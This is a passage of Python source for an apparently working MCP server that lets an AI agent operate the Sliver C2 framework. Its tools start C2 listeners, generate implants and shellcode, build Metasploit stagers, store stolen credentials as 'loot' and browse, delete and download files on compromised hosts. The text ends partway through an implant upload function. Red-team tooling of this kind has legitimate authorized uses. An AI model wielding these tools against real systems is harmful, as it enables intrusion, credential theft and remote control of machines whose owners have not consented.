#!/usr/bin/env python3
"""MCP Server for Sliver C2 Framework — provides full operator control via MCP tools."""

import asyncio
import base64
import json
import logging
import os
import sys
from datetime import datetime
from typing import Any, Optional

from google.protobuf.json_format import MessageToDict
from mcp.server.mcpserver import MCPServer as FastMCP

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "venv", "lib", "python3.14", "site-packages"))
import sliver
from sliver.protobuf import client_pb2, common_pb2, sliver_pb2

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("sliver-mcp")

OPERATOR_CONFIG = os.environ.get(
    "SLIVER_CONFIG",
    "/home/kaptaan/C2/sliver/profiles/mcp_local_127.0.0.1.cfg",
)

mcp = FastMCP(
    "Sliver C2",
    version="1.0.0",
    description="Full operator control of the Sliver C2 framework",
)

_client: Optional[sliver.SliverClient] = None
_config: Optional[sliver.SliverClientConfig] = None


import functools


def _safe_tool(func):
    @functools.wraps(func)
    async def wrapper(*args, **kwargs):
        try:
            return await func(*args, **kwargs)
        except Exception as e:
            return json.dumps({"error": type(e).__name__, "message": str(e)})
    return wrapper


def _pb_to_dict(pb) -> dict:
    if pb is None:
        return {}
    if isinstance(pb, asyncio.Future):
        return {"_beacon_task": "queued — result not yet available, check beacon tasks"}
    return MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)


def _ts(epoch: int) -> str:
    if epoch <= 0:
        return "never"
    return datetime.utcfromtimestamp(epoch).strftime("%Y-%m-%d %H:%M:%S UTC")


async def _get_client() -> sliver.SliverClient:
    global _client, _config
    if _client is not None:
        try:
            if _client.is_connected():
                return _client
        except Exception:
            pass
    _config = sliver.SliverClientConfig.parse_config_file(OPERATOR_CONFIG)
    _client = sliver.SliverClient(_config)
    await _client.connect()
    return _client


async def _interact_session(session_id: str):
    client = await _get_client()
    session = await client.interact_session(session_id)
    if session is None:
        raise ValueError(f"Session {session_id} not found")
    return session


async def _interact_beacon(beacon_id: str):
    client = await _get_client()
    beacon = await client.interact_beacon(beacon_id)
    if beacon is None:
        raise ValueError(f"Beacon {beacon_id} not found")
    return beacon


async def _interact(implant_id: str, implant_type: str):
    if implant_type == "session":
        return await _interact_session(implant_id)
    elif implant_type == "beacon":
        return await _interact_beacon(implant_id)
    else:
        raise ValueError("implant_type must be 'session' or 'beacon'")


async def _require_wg(implant_id: str, implant_type: str):
    """Check that the implant uses WireGuard transport. Sliver server crashes on WG RPCs with non-WG implants."""
    client = await _get_client()
    if implant_type == "session":
        sess = await client.session_by_id(implant_id)
        transport = sess.Transport if sess else ""
    else:
        beacon = await client.beacon_by_id(implant_id)
        transport = beacon.Transport if beacon else ""
    if "wg" not in transport.lower():
        raise ValueError(f"WireGuard tools require a WG transport implant. This implant uses '{transport or 'non-WG'}' transport.")


async def _resolve_result(result, timeout: int = 0):
    """Resolve a beacon task future or return the protobuf result directly.
    For beacons: if timeout > 0, wait up to that many seconds for the result.
    Otherwise return immediately with the task-queued status."""
    if isinstance(result, asyncio.Future):
        if timeout > 0:
            try:
                return await asyncio.wait_for(result, timeout=timeout)
            except asyncio.TimeoutError:
                return None
        return result
    return result


def _is_future(result) -> bool:
    return isinstance(result, asyncio.Future)


def _format_implant_result(result, binary_fields: dict[str, str] | None = None) -> str:
    """Format an implant command result, handling both direct protobuf results
    and beacon futures (which are queued tasks awaiting check-in).

    binary_fields: mapping of field_name -> encoding ('b64' or 'text') for fields
    that contain binary data needing special serialization."""
    if _is_future(result):
        return json.dumps({
            "status": "task_queued",
            "note": "Beacon task queued. The beacon will execute this on next check-in. Use list_beacon_tasks to check results.",
        })
    d = _pb_to_dict(result)
    if binary_fields:
        for field, encoding in binary_fields.items():
            parts = field.split(".")
            obj = result
            for p in parts:
                obj = getattr(obj, p, None)
                if obj is None:
                    break
            if obj:
                dict_ref = d
                for p in parts[:-1]:
                    dict_ref = dict_ref.get(p, {})
                if encoding == "b64":
                    dict_ref[parts[-1]] = base64.b64encode(obj).decode()
                    dict_ref[f"_{parts[-1]}_size_bytes"] = len(obj)
                elif encoding == "text":
                    try:
                        dict_ref[parts[-1]] = obj.decode("utf-8", errors="replace")
                    except Exception:
                        dict_ref[parts[-1]] = base64.b64encode(obj).decode()
                elif encoding == "size_only":
                    dict_ref[parts[-1]] = f"<{len(obj)} bytes>"
    return json.dumps(d, indent=2)


# ═══════════════════════════════════════════════════════════════════════
# SERVER MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def server_version() -> str:
    """Get Sliver server version information."""
    client = await _get_client()
    ver = await client.version()
    return json.dumps(_pb_to_dict(ver), indent=2)


@mcp.tool()
@_safe_tool
async def list_operators() -> str:
    """List all operators connected to the Sliver server and their online status."""
    client = await _get_client()
    ops = await client.operators()
    return json.dumps([_pb_to_dict(o) for o in ops], indent=2)


# ═══════════════════════════════════════════════════════════════════════
# SESSION MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_sessions() -> str:
    """List all active sessions on the Sliver server."""
    client = await _get_client()
    sessions = await client.sessions()
    results = []
    for s in sessions:
        d = _pb_to_dict(s)
        d["LastCheckin_str"] = _ts(s.LastCheckin)
        results.append(d)
    return json.dumps(results, indent=2)


@mcp.tool()
@_safe_tool
async def get_session(session_id: str) -> str:
    """Get detailed information about a specific session.

    Args:
        session_id: The session ID to query.
    """
    client = await _get_client()
    session = await client.session_by_id(session_id)
    if session is None:
        return json.dumps({"error": f"Session {session_id} not found"})
    d = _pb_to_dict(session)
    d["LastCheckin_str"] = _ts(session.LastCheckin)
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def rename_session(session_id: str, name: str) -> str:
    """Rename a session.

    Args:
        session_id: The session ID to rename.
        name: The new name for the session.
    """
    client = await _get_client()
    await client.rename_session(session_id, name)
    return json.dumps({"status": "success", "session_id": session_id, "new_name": name})


@mcp.tool()
@_safe_tool
async def kill_session(session_id: str, force: bool = False) -> str:
    """Kill/terminate a session.

    Args:
        session_id: The session ID to kill.
        force: Force kill the session.
    """
    client = await _get_client()
    await client.kill_session(session_id, force=force)
    return json.dumps({"status": "killed", "session_id": session_id})


# ═══════════════════════════════════════════════════════════════════════
# BEACON MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_beacons() -> str:
    """List all active beacons on the Sliver server."""
    client = await _get_client()
    beacons = await client.beacons()
    results = []
    for b in beacons:
        d = _pb_to_dict(b)
        d["LastCheckin_str"] = _ts(b.LastCheckin)
        results.append(d)
    return json.dumps(results, indent=2)


@mcp.tool()
@_safe_tool
async def get_beacon(beacon_id: str) -> str:
    """Get detailed information about a specific beacon.

    Args:
        beacon_id: The beacon ID to query.
    """
    client = await _get_client()
    beacon = await client.beacon_by_id(beacon_id)
    if beacon is None:
        return json.dumps({"error": f"Beacon {beacon_id} not found"})
    d = _pb_to_dict(beacon)
    d["LastCheckin_str"] = _ts(beacon.LastCheckin)
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def rename_beacon(beacon_id: str, name: str) -> str:
    """Rename a beacon.

    Args:
        beacon_id: The beacon ID to rename.
        name: The new name for the beacon.
    """
    client = await _get_client()
    await client.rename_beacon(beacon_id, name)
    return json.dumps({"status": "success", "beacon_id": beacon_id, "new_name": name})


@mcp.tool()
@_safe_tool
async def kill_beacon(beacon_id: str) -> str:
    """Remove/kill a beacon from the server.

    Args:
        beacon_id: The beacon ID to remove.
    """
    client = await _get_client()
    await client.kill_beacon(beacon_id)
    return json.dumps({"status": "removed", "beacon_id": beacon_id})


@mcp.tool()
@_safe_tool
async def list_beacon_tasks(beacon_id: str) -> str:
    """List all tasks queued/completed for a beacon.

    Args:
        beacon_id: The beacon ID to list tasks for.
    """
    client = await _get_client()
    tasks = await client.beacon_tasks(beacon_id)
    return json.dumps([_pb_to_dict(t) for t in tasks], indent=2)


@mcp.tool()
@_safe_tool
async def get_beacon_task_content(task_id: str) -> str:
    """Get the content/result of a specific beacon task.

    Args:
        task_id: The task ID to get content for.
    """
    client = await _get_client()
    task = await client.beacon_task_content(task_id)
    return json.dumps(_pb_to_dict(task), indent=2)


@mcp.tool()
@_safe_tool
async def cancel_beacon_task(task_id: str) -> str:
    """Cancel a pending beacon task.

    Args:
        task_id: The task ID to cancel.
    """
    client = await _get_client()
    task = client_pb2.BeaconTask(ID=task_id)
    result = await client._stub.CancelBeaconTask(task)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# JOB MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_jobs() -> str:
    """List all active jobs (listeners, etc.) on the Sliver server."""
    client = await _get_client()
    jobs = await client.jobs()
    return json.dumps([_pb_to_dict(j) for j in jobs], indent=2)


@mcp.tool()
@_safe_tool
async def get_job(job_id: int) -> str:
    """Get information about a specific job.

    Args:
        job_id: The numeric job ID to query.
    """
    client = await _get_client()
    job = await client.job_by_id(job_id)
    if job is None:
        return json.dumps({"error": f"Job {job_id} not found"})
    return json.dumps(_pb_to_dict(job), indent=2)


@mcp.tool()
@_safe_tool
async def kill_job(job_id: int) -> str:
    """Kill/stop a job (listener, etc.).

    Args:
        job_id: The numeric job ID to kill.
    """
    client = await _get_client()
    try:
        result = await client.kill_job(job_id)
    except Exception as e:
        return json.dumps({"error": str(e), "job_id": job_id})
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# LISTENERS
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def start_mtls_listener(
    host: str = "0.0.0.0", port: int = 8888, persistent: bool = False
) -> str:
    """Start a mutual TLS (mTLS) C2 listener.

    Args:
        host: Host interface to bind to.
        port: TCP port number.
        persistent: Auto-start with server.
    """
    client = await _get_client()
    result = await client.start_mtls_listener(host=host, port=port, persistent=persistent)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_wg_listener(
    tun_ip: str,
    port: int = 53,
    n_port: int = 8888,
    key_port: int = 1337,
    persistent: bool = False,
) -> str:
    """Start a WireGuard C2 listener.

    Args:
        tun_ip: Virtual TUN IP address.
        port: UDP port.
        n_port: Virtual TUN port number.
        key_port: Key exchange port.
        persistent: Auto-start with server.
    """
    client = await _get_client()
    result = await client.start_wg_listener(
        tun_ip=tun_ip, port=port, n_port=n_port, key_port=key_port, persistent=persistent
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_dns_listener(
    domains: list[str],
    host: str = "0.0.0.0",
    port: int = 53,
    canaries: bool = True,
    persistent: bool = False,
    enforce_otp: bool = True,
) -> str:
    """Start a DNS C2 listener.

    Args:
        domains: List of C2 domains.
        host: Host interface to bind to.
        port: UDP port.
        canaries: Enable DNS canaries.
        persistent: Auto-start with server.
        enforce_otp: Enforce OTP authentication.
    """
    client = await _get_client()
    result = await client.start_dns_listener(
        domains=domains, host=host, port=port, canaries=canaries,
        persistent=persistent, enforce_otp=enforce_otp,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_http_listener(
    host: str = "0.0.0.0",
    port: int = 80,
    website: str = "",
    domain: str = "",
    persistent: bool = False,
) -> str:
    """Start an HTTP C2 listener.

    Args:
        host: Host interface to bind to.
        port: TCP port.
        website: Website name to host.
        domain: Domain name for the HTTP server.
        persistent: Auto-start with server.
    """
    client = await _get_client()
    result = await client.start_http_listener(
        host=host, port=port, website=website, domain=domain, persistent=persistent
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_https_listener(
    host: str = "0.0.0.0",
    port: int = 443,
    website: str = "",
    domain: str = "",
    acme: bool = False,
    persistent: bool = False,
    enforce_otp: bool = True,
    randomize_jarm: bool = True,
    long_poll_timeout: int = 1,
    long_poll_jitter: int = 2,
) -> str:
    """Start an HTTPS C2 listener.

    Args:
        host: Host interface to bind to.
        port: TCP port.
        website: Website name to host.
        domain: Domain name.
        acme: Use Let's Encrypt for TLS.
        persistent: Auto-start with server.
        enforce_otp: Enforce OTP authentication.
        randomize_jarm: Randomize JARM fingerprint.
        long_poll_timeout: Long poll timeout seconds.
        long_poll_jitter: Long poll jitter seconds.
    """
    client = await _get_client()
    result = await client.start_https_listener(
        host=host, port=port, website=website, domain=domain,
        acme=acme, persistent=persistent, enforce_otp=enforce_otp,
        randomize_jarm=randomize_jarm, long_poll_timeout=long_poll_timeout,
        long_poll_jitter=long_poll_jitter,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_tcp_stager_listener(
    host: str, port: int, data_b64: str
) -> str:
    """Start a TCP stager listener.

    Args:
        host: Host interface to bind to.
        port: TCP port.
        data_b64: Base64-encoded stage binary data.
    """
    client = await _get_client()
    result = await client.start_tcp_stager_listener(host, port, base64.b64decode(data_b64))
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_http_stager_listener(
    host: str, port: int, data_b64: str
) -> str:
    """Start an HTTP stager listener.

    Args:
        host: Host interface to bind to.
        port: TCP port.
        data_b64: Base64-encoded stage binary data.
    """
    client = await _get_client()
    result = await client.start_http_stager_listener(host, port, base64.b64decode(data_b64))
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_https_stager_listener(
    host: str, port: int, data_b64: str, acme: bool = False
) -> str:
    """Start an HTTPS stager listener.

    Args:
        host: Host interface to bind to.
        port: TCP port.
        data_b64: Base64-encoded stage binary data.
        acme: Use ACME for TLS certificate.
    """
    client = await _get_client()
    result = await client.start_https_stager_listener(
        host, port, base64.b64decode(data_b64), cert=b"", key=b"", acme=acme
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT GENERATION & BUILDS
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def generate_implant(config_json: str) -> str:
    """Generate a new implant binary. The config is a JSON object representing ImplantConfig protobuf fields.

    IMPORTANT field notes:
    - C2: list of objects. Each C2 entry uses 'Options' (NOT 'URL') for the connection string,
      e.g. {"Options": "mtls://host:port", "Priority": 0}. The 'URL' field is unused.
      Supported schemes: mtls://, wg://, http://, https://, dns://
    - Format: integer enum — SHARED_LIB=0, SHELLCODE=1, EXECUTABLE=2, SERVICE=3, EXTERNAL=4
    - IsBeacon: true for beacon, false for session
    - BeaconInterval/BeaconJitter: nanoseconds (e.g. 30000000000 = 30s)
    - GOOS/GOARCH: target OS/arch (e.g. "linux"/"amd64", "windows"/"amd64")

    Example config:
    {"IsBeacon":true,"GOOS":"linux","GOARCH":"amd64","Name":"my_beacon",
     "C2":[{"Options":"mtls://10.0.0.1:8888","Priority":0}],
     "Format":2,"BeaconInterval":30000000000,"BeaconJitter":5000000000}

    Args:
        config_json: JSON string of ImplantConfig fields.
    """
    client = await _get_client()
    from google.protobuf.json_format import ParseDict
    cfg = json.loads(config_json)
    for c2 in cfg.get("C2", []):
        if c2.get("URL") and not c2.get("Options"):
            c2["Options"] = c2.pop("URL")
    if isinstance(cfg.get("Format"), str):
        fmt_map = {"SHARED_LIB": 0, "SHELLCODE": 1, "EXECUTABLE": 2, "SERVICE": 3, "EXTERNAL": 4}
        cfg["Format"] = fmt_map.get(cfg["Format"].upper(), 2)
    config = ParseDict(cfg, client_pb2.ImplantConfig())
    result = await client.generate_implant(config)
    d = _pb_to_dict(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = f"<{len(result.File.Data)} bytes, base64 available via regenerate>"
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def regenerate_implant(implant_name: str) -> str:
    """Regenerate a previously built implant by name and return it as base64.

    Args:
        implant_name: Name of the implant to regenerate.
    """
    client = await _get_client()
    result = await client.regenerate_implant(implant_name)
    d = _pb_to_dict(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = base64.b64encode(result.File.Data).decode()
        d["File"]["_size_bytes"] = len(result.File.Data)
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def list_implant_builds() -> str:
    """List all historical implant builds and their configurations."""
    client = await _get_client()
    builds = await client.implant_builds()
    results = {}
    for name, config in builds.items():
        results[name] = _pb_to_dict(config)
    return json.dumps(results, indent=2)


@mcp.tool()
@_safe_tool
async def delete_implant_build(implant_name: str) -> str:
    """Delete a historical implant build by name.

    WARNING: Sliver server may crash if the build does not exist.
    This tool pre-checks existence before deleting.

    Args:
        implant_name: Name of the implant build to delete.
    """
    client = await _get_client()
    builds = await client.implant_builds()
    if implant_name not in builds:
        return json.dumps({"error": "BuildNotFound", "message": f"Build '{implant_name}' does not exist. Available builds: {list(builds.keys())}"})
    await client.delete_implant_build(implant_name)
    return json.dumps({"status": "deleted", "implant_name": implant_name})


@mcp.tool()
@_safe_tool
async def list_canaries() -> str:
    """List DNS canaries generated during implant builds."""
    client = await _get_client()
    canaries = await client.canaries()
    return json.dumps([_pb_to_dict(c) for c in canaries], indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT PROFILES
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_implant_profiles() -> str:
    """List all implant configuration profiles."""
    client = await _get_client()
    profiles = await client.implant_profiles()
    return json.dumps([_pb_to_dict(p) for p in profiles], indent=2)


@mcp.tool()
@_safe_tool
async def delete_implant_profile(profile_name: str) -> str:
    """Delete an implant profile by name.

    WARNING: Sliver server crashes if the profile does not exist.
    This tool pre-checks existence before deleting.

    Args:
        profile_name: Name of the profile to delete.
    """
    client = await _get_client()
    profiles = await client.implant_profiles()
    if not any(p.Name == profile_name for p in profiles):
        return json.dumps({"error": "ProfileNotFound", "message": f"Profile '{profile_name}' does not exist. Available profiles: {[p.Name for p in profiles]}"})
    await client.delete_implant_profile(profile_name)
    return json.dumps({"status": "deleted", "profile_name": profile_name})


@mcp.tool()
@_safe_tool
async def save_implant_profile(profile_json: str) -> str:
    """Save an implant configuration profile. The JSON should contain 'Name' and 'Config' fields.
    Note: may fail with 'invalid UTF-8' due to sliver-py/server protobuf version mismatch.

    Args:
        profile_json: JSON string with 'Name' and 'Config' (an ImplantConfig object).
    """
    client = await _get_client()
    from google.protobuf.json_format import ParseDict
    profile = ParseDict(json.loads(profile_json), client_pb2.ImplantProfile())
    result = await client.save_implant_profile(profile)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# WIREGUARD
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def generate_wg_client_config() -> str:
    """Generate a new WireGuard client configuration."""
    client = await _get_client()
    result = await client.generate_wg_client_config()
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def generate_unique_wg_ip() -> str:
    """Generate a unique IP address for WireGuard."""
    client = await _get_client()
    result = await client.generate_wg_ip()
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# MSF / SHELLCODE
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def generate_msf_stager(
    arch: str, format: str, host: str, port: int, os_target: str,
    protocol: str = "TCP", badchars: list[str] | None = None,
) -> str:
    """Generate a Metasploit stager on the server (requires MSF on server).

    Args:
        arch: CPU architecture (e.g. x86, x64).
        format: Binary format.
        host: LHOST.
        port: LPORT.
        os_target: Target OS.
        protocol: Stage protocol (TCP, HTTP, HTTPS).
        badchars: List of bad characters to avoid.
    """
    client = await _get_client()
    proto_map = {"TCP": client_pb2.TCP, "HTTP": client_pb2.HTTP, "HTTPS": client_pb2.HTTPS}
    result = await client.generate_msf_stager(
        arch=arch, format=format, host=host, port=port, os=os_target,
        protocol=proto_map.get(protocol.upper(), client_pb2.TCP),
        badchars=badchars,
    )
    d = _pb_to_dict(result)
    if result.Data:
        d["Data"] = base64.b64encode(result.Data).decode()
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def generate_shellcode(data_b64: str, function_name: str, arguments: str = "") -> str:
    """Generate Donut shellcode from a DLL.

    WARNING: Sliver server crashes if the input is not a valid PE/DLL binary.
    This tool validates the PE header before sending.

    Args:
        data_b64: Base64-encoded DLL data (must be a valid PE binary).
        function_name: Function to call in the DLL.
        arguments: Arguments to pass to the function.
    """
    raw = base64.b64decode(data_b64)
    if len(raw) < 64 or raw[:2] != b"MZ":
        return json.dumps({"error": "InvalidPE", "message": "Data does not appear to be a valid PE/DLL binary (missing MZ header). Sliver server will crash on invalid input."})
    client = await _get_client()
    result = await client.shellcode(
        data=raw, function_name=function_name, arguments=arguments
    )
    d = _pb_to_dict(result)
    if result.Data:
        d["Data"] = base64.b64encode(result.Data).decode()
    return json.dumps(d, indent=2)


@mcp.tool()
@_safe_tool
async def get_compiler_info() -> str:
    """Get information about the server's compiler configuration."""
    client = await _get_client()
    result = await client._stub.GetCompiler(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def list_shellcode_encoders() -> str:
    """List available shellcode encoders."""
    client = await _get_client()
    result = await client._stub.ShellcodeEncoderMap(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# WEBSITES
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_websites() -> str:
    """List all websites hosted by the Sliver server."""
    client = await _get_client()
    websites = await client.websites()
    return json.dumps([_pb_to_dict(w) for w in websites], indent=2)


@mcp.tool()
@_safe_tool
async def get_website(name: str) -> str:
    """Get detailed information about a specific website. Returns NOT_FOUND if the website does not exist.

    Args:
        name: Website name.
    """
    client = await _get_client()
    result = await client._stub.Website(client_pb2.Website(Name=name))
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def remove_website(name: str) -> str:
    """Remove a website and all its content.

    Args:
        name: Website name to remove.
    """
    client = await _get_client()
    await client.remove_website(name)
    return json.dumps({"status": "removed", "name": name})


@mcp.tool()
@_safe_tool
async def add_website_content(
    name: str, web_path: str, content_type: str, content_b64: str
) -> str:
    """Add content to a website. The website must already exist on the server (create via Sliver console 'websites create' or an HTTP/HTTPS listener).

    Args:
        name: Website name (must already exist on the server).
        web_path: URL path to bind the content to (e.g. /index.html).
        content_type: HTTP Content-Type header value.
        content_b64: Base64-encoded content.
    """
    client = await _get_client()
    result = await client.add_website_content(
        name=name, web_path=web_path, content_type=content_type,
        content=base64.b64decode(content_b64),
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def update_website_content(
    name: str, web_path: str, content_type: str, content_b64: str
) -> str:
    """Update existing content on a website. The website must already exist on the server.

    Args:
        name: Website name (must already exist on the server).
        web_path: URL path of the content to update.
        content_type: HTTP Content-Type header value.
        content_b64: Base64-encoded new content.
    """
    client = await _get_client()
    result = await client.update_website_content(
        name=name, web_path=web_path, content_type=content_type,
        content=base64.b64decode(content_b64),
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def remove_website_content(name: str, paths: list[str]) -> str:
    """Remove content from a website.

    Args:
        name: Website name.
        paths: List of URL paths to remove.
    """
    client = await _get_client()
    result = await client.remove_website_content(name=name, paths=paths)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# HOST / IOC MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_hosts() -> str:
    """List all hosts tracked by the Sliver server."""
    client = await _get_client()
    result = await client._stub.Hosts(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def get_host(host_id: str) -> str:
    """Get detailed information about a tracked host including IOCs.

    Args:
        host_id: The host UUID.
    """
    client = await _get_client()
    result = await client._stub.Host(client_pb2.Host(HostUUID=host_id))
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def remove_host(host_id: str) -> str:
    """Remove a tracked host.

    Args:
        host_id: The host UUID to remove.
    """
    client = await _get_client()
    await client._stub.HostRm(client_pb2.Host(HostUUID=host_id))
    return json.dumps({"status": "removed", "host_id": host_id})


@mcp.tool()
@_safe_tool
async def remove_host_ioc(ioc_id: str) -> str:
    """Remove a specific IOC from a host.

    Args:
        ioc_id: The IOC ID to remove.
    """
    client = await _get_client()
    await client._stub.HostIOCRm(client_pb2.IOC(ID=ioc_id))
    return json.dumps({"status": "removed", "ioc_id": ioc_id})


# ═══════════════════════════════════════════════════════════════════════
# LOOT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def list_loot() -> str:
    """List all loot stored on the Sliver server."""
    client = await _get_client()
    result = await client._stub.LootAll(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def add_loot(
    name: str, loot_type: int = 1, credential_type: int = 0,
    file_type: int = 0, file_name: str = "", data_b64: str = "",
) -> str:
    """Add loot to the server.

    Args:
        name: Loot name.
        loot_type: Loot type (1=LOOT_FILE, 2=LOOT_CREDENTIAL).
        credential_type: Credential type (0=NO_CREDENTIAL, 1=USER_PASSWORD, 2=API_KEY, 3=FILE).
        file_type: File type (0=NO_FILE, 1=BINARY, 2=TEXT).
        file_name: File name for file loot.
        data_b64: Base64-encoded loot data.
    """
    client = await _get_client()
    loot = client_pb2.Loot(
        Name=name, Type=loot_type, CredentialType=credential_type,
        FileType=file_type,
    )
    if file_name:
        loot.File.Name = file_name
    if data_b64:
        loot.File.Data = base64.b64decode(data_b64)
    result = await client._stub.LootAdd(loot)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def remove_loot(loot_id: str) -> str:
    """Remove loot from the server.

    Args:
        loot_id: The loot ID to remove.
    """
    client = await _get_client()
    await client._stub.LootRm(client_pb2.Loot(LootID=loot_id))
    return json.dumps({"status": "removed", "loot_id": loot_id})


@mcp.tool()
@_safe_tool
async def get_loot_content(loot_id: str) -> str:
    """Get the content of a specific loot entry.

    Args:
        loot_id: The loot ID to retrieve.
    """
    client = await _get_client()
    result = await client._stub.LootContent(client_pb2.Loot(LootID=loot_id))
    d = _pb_to_dict(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = base64.b64encode(result.File.Data).decode()
    return json.dumps(d, indent=2)


# ═══════════════════════════════════════════════════════════════════════
# MONITORING
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def monitor_start() -> str:
    """Start the Watchtower monitoring subsystem (watches for new threats against implants). Requires Watchtower provider credentials configured on the server; returns an error if not set up."""
    client = await _get_client()
    result = await client._stub.MonitorStart(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def monitor_stop() -> str:
    """Stop the monitoring subsystem."""
    client = await _get_client()
    await client._stub.MonitorStop(common_pb2.Empty())
    return json.dumps({"status": "stopped"})


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — FILE SYSTEM
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_ls(
    implant_id: str, remote_path: str = ".", implant_type: str = "session"
) -> str:
    """List directory contents on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Path to list (default: current directory).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.ls(remote_path)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_cd(implant_id: str, remote_path: str, implant_type: str = "session") -> str:
    """Change the implant's working directory.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Path to change to.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.cd(remote_path)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_pwd(implant_id: str, implant_type: str = "session") -> str:
    """Get the implant's current working directory.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.pwd()
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_mkdir(
    implant_id: str, remote_path: str, implant_type: str = "session"
) -> str:
    """Create a directory on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Directory path to create.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.mkdir(remote_path)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_rm(
    implant_id: str, remote_path: str, implant_type: str = "session",
    recursive: bool = False, force: bool = False,
) -> str:
    """Remove a file or directory on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Path to remove.
        implant_type: 'session' or 'beacon'.
        recursive: Recursively remove.
        force: Force removal.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.rm(remote_path, recursive=recursive, force=force)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_download(
    implant_id: str, remote_path: str, implant_type: str = "session",
    recurse: bool = False,
) -> str:
    """Download a file from the implant's host. Returns base64-encoded data.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Path to download.
        implant_type: 'session' or 'beacon'.
        recurse: Download directories recursively.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.download(remote_path, recurse=recurse)
    return _format_implant_result(result, {"Data": "b64"})


@mcp.tool()
@_safe_tool
async def implant_upload(
    implant_id: str, remote_path: str, data_b64: str,
    implant_type: str = "session", is_ioc: bool = False,
